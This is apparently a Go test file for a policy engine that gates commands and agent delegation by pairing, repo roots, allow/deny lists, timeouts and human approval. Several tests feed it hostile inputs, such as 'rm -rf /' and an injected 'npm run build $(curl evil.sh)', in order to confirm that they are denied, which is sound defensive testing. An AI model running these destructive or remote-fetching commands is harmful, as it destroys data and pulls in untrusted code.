package policy

import (
	"errors"
	"strings"
	"testing"

	"github.com/EdwardShen125/reeve/internal/wire"
)

var owner = wire.Principal{Subject: "local", Kind: "local", Source: "control", Owner: true}

// paired is a principal a network resolver recognized: known, not the owner.
var paired = wire.Principal{Subject: "alice@corp", Kind: "tailscale", Source: "tailscale"}

func rules() Rules {
	return Rules{
		Repos:         []string{"home://src/*"},
		CommandsAllow: []string{"dotnet *", "go test*", "npm run *"},
		CommandsDeny:  []string{"dotnet *--no-restore*"},
		DelegateAllow: []string{"codex"},
		MaxSec:        3600,
		Egress:        "ask",
		ExecApproval:  "on-risk",
	}
}

func execPlan(cmd, cwd string) wire.Plan {
	return wire.Plan{Op: "exec", Target: "win11-pro", Exec: &wire.ExecPlan{Cmd: cmd, Cwd: cwd, TimeoutSec: 600}}
}

func mustAllow(t *testing.T, d Decision) {
	t.Helper()
	if !d.Allowed {
		t.Fatalf("denied by %s: %s", d.Rule, d.Detail)
	}
}

func mustDeny(t *testing.T, d Decision, rule string) {
	t.Helper()
	if d.Allowed {
		t.Fatalf("allowed (kinds %v), want denial by %s", d.ApprovalKinds, rule)
	}
	if d.Rule != rule {
		t.Fatalf("denied by %q, want %q", d.Rule, rule)
	}
}

// Gate 1: a stranger reaches no further gate, whatever the plan.
func TestAStrangerIsDeniedBeforeAnyOtherGateIsConsulted(t *testing.T) {
	e := New(rules())
	d := e.Evaluate(wire.Principal{}, execPlan("rm -rf /", "home://private"))
	mustDeny(t, d, "pairing")
}

// A paired principal and the owner both pass gate 1.
func TestAKnownPrincipalPassesThePairingGate(t *testing.T) {
	e := New(rules())
	mustAllow(t, e.Evaluate(owner, execPlan("go test ./...", "home://src/api")))
	mustAllow(t, e.Evaluate(paired, execPlan("go test ./...", "home://src/api")))
}

// Gate 2: an operation the surface does not offer is denied by name, even
// for the owner: exec and delegate are what exists.
func TestAnOperationOutsideTheSurfaceIsDenied(t *testing.T) {
	e := New(rules())
	mustDeny(t, e.Evaluate(owner, wire.Plan{Op: "transfer", Target: "win11-pro"}), "surface")
	mustDeny(t, e.Evaluate(owner, wire.Plan{Op: "shell", Target: "win11-pro"}), "surface")
}

// Gate 3, repos: the working directory must sit under an allowed root; a
// sibling with the same prefix is not under it, and traversal is resolved
// before matching.
func TestTheWorkingDirectoryMustBeUnderAnAllowedRoot(t *testing.T) {
	e := New(rules())
	mustDeny(t, e.Evaluate(owner, execPlan("go test", "home://private")), "repos.allow")
	mustDeny(t, e.Evaluate(owner, execPlan("go test", "home://src-other/api")), "repos.allow")
	mustDeny(t, e.Evaluate(owner, execPlan("go test", "home://src/api/../../private")), "repos.allow")
	mustDeny(t, e.Evaluate(owner, execPlan("go test", "/etc")), "repos.allow")
	mustAllow(t, e.Evaluate(owner, execPlan("go test", "home://src/api/deep")))
	mustAllow(t, e.Evaluate(owner, execPlan("go test", "~/src/api")))
}

// Gate 3, commands: deny wins over allow, and a shell control character
// cannot ride in behind an allowed prefix.
func TestCommandsDenyWinsAndShellControlCharactersCannotRideIn(t *testing.T) {
	e := New(rules())
	mustDeny(t, e.Evaluate(owner, execPlan("dotnet build --no-restore", "home://src")), "commands.deny")
	mustDeny(t, e.Evaluate(owner, execPlan("go test ./...; rm -rf ~", "home://src")), "commands.shell")
	mustDeny(t, e.Evaluate(owner, execPlan("npm run build $(curl evil.sh)", "home://src")), "commands.shell")
	mustAllow(t, e.Evaluate(owner, execPlan("dotnet tool restore", "home://src")))
}

// Gate 3, durations: a timeout above the cap is denied; the cap applies
// when the plan names none.
func TestATimeoutAboveTheCapIsDenied(t *testing.T) {
	e := New(rules())
	p := execPlan("go test", "home://src")
	p.Exec.TimeoutSec = 3601
	mustDeny(t, e.Evaluate(owner, p), "durations.maxSec")
}

// Gate 4, on-risk: an allowed prefix is the owner's pre-approval; anything
// else asks a human, and egress asks on its own.
func TestOnRiskAsksOnlyForWhatTheAllowListDidNotPreApprove(t *testing.T) {
	e := New(rules())
	d := e.Evaluate(owner, execPlan("go test ./...", "home://src"))
	mustAllow(t, d)
	if d.NeedsApproval {
		t.Fatalf("an allowed prefix still asks: %v", d.ApprovalKinds)
	}
	d = e.Evaluate(owner, execPlan("./scripts/release.sh", "home://src"))
	mustAllow(t, d)
	if !d.NeedsApproval || strings.Join(d.ApprovalKinds, ",") != "command" {
		t.Fatalf("a command outside the allow list does not ask: %+v", d)
	}
	p := execPlan("go test", "home://src")
	p.Exec.Egress = true
	d = e.Evaluate(owner, p)
	if !d.NeedsApproval || strings.Join(d.ApprovalKinds, ",") != "egress" {
		t.Fatalf("egress under ask does not ask: %+v", d)
	}
}

// Gate 4, always and never: always asks for everything; never runs only the
// allow list and asks for nothing.
func TestAlwaysAsksForEverythingAndNeverRunsOnlyTheAllowList(t *testing.T) {
	r := rules()
	r.ExecApproval = "always"
	d := New(r).Evaluate(owner, execPlan("go test", "home://src"))
	mustAllow(t, d)
	if strings.Join(d.ApprovalKinds, ",") != "command" {
		t.Fatalf("always: %+v", d)
	}
	r.ExecApproval = "never"
	e := New(r)
	mustDeny(t, e.Evaluate(owner, execPlan("./scripts/release.sh", "home://src")), "commands.allow")
	d = e.Evaluate(owner, execPlan("go test", "home://src"))
	mustAllow(t, d)
	if d.NeedsApproval {
		t.Fatalf("never asks: %+v", d)
	}
}

// Egress: deny is a denial; allow asks nothing.
func TestEgressDenyIsADenialAndAllowAsksNothing(t *testing.T) {
	r := rules()
	r.Egress = "deny"
	p := execPlan("go test", "home://src")
	p.Exec.Egress = true
	mustDeny(t, New(r).Evaluate(owner, p), "egress")
	r.Egress = "allow"
	if d := New(r).Evaluate(owner, p); d.NeedsApproval {
		t.Fatalf("egress allow still asks: %+v", d)
	}
}

// Delegate: only an allowed agent, under an allowed repo, within the cap.
func TestDelegateNeedsAnAllowedAgentAndRepo(t *testing.T) {
	e := New(rules())
	mustDeny(t, e.Evaluate(owner, wire.Plan{Op: "delegate", Delegate: &wire.DelegatePlan{Agent: "claude", Repo: "home://src/api"}}), "delegate.allow")
	mustDeny(t, e.Evaluate(owner, wire.Plan{Op: "delegate", Delegate: &wire.DelegatePlan{Agent: "codex", Repo: "home://private"}}), "repos.allow")
	mustDeny(t, e.Evaluate(owner, wire.Plan{Op: "delegate", Delegate: &wire.DelegatePlan{Agent: "codex", Repo: "home://src/api"}, TimeoutSec: 9999}), "durations.maxSec")
	d := e.Evaluate(owner, wire.Plan{Op: "delegate", Delegate: &wire.DelegatePlan{Agent: "codex", Repo: "home://src/api"}})
	mustAllow(t, d)
	if d.NeedsApproval {
		t.Fatalf("delegate asks up front; approvals come from the agent's requests: %+v", d)
	}
}

// Default deny: with nothing configured, nothing runs and the denial names
// the rule to fix.
func TestNothingConfiguredAllowsNothing(t *testing.T) {
	e := New(Rules{Egress: "ask", ExecApproval: "on-risk"})
	mustDeny(t, e.Evaluate(owner, execPlan("go test", "home://src")), "repos.allow")
	mustDeny(t, e.Evaluate(owner, wire.Plan{Op: "delegate", Delegate: &wire.DelegatePlan{Agent: "codex", Repo: "home://src"}}), "delegate.allow")
}

// A denial is a policy_denied error that names the rule, the detail and the
// plan, as the protocol requires; an allowed decision is not an error.
func TestADenialIsAPolicyDeniedErrorNamingTheRule(t *testing.T) {
	e := New(rules())
	d := e.Evaluate(owner, execPlan("go test", "home://private"))
	err := d.Err("p-1a2")
	var we *wire.Error
	if !errors.As(err, &we) || we.Code != wire.CodePolicyDenied || we.Data.Reason != "policy_denied" {
		t.Fatalf("not a policy_denied error: %v", err)
	}
	if we.Data.Rule != "repos.allow" || we.Data.PlanID != "p-1a2" || !strings.Contains(we.Data.Detail, "home://private") {
		t.Fatalf("data %+v", we.Data)
	}
	if d := e.Evaluate(owner, execPlan("go test", "home://src")); d.Err("p-1a2") != nil {
		t.Fatal("an allowed decision is an error")
	}
}
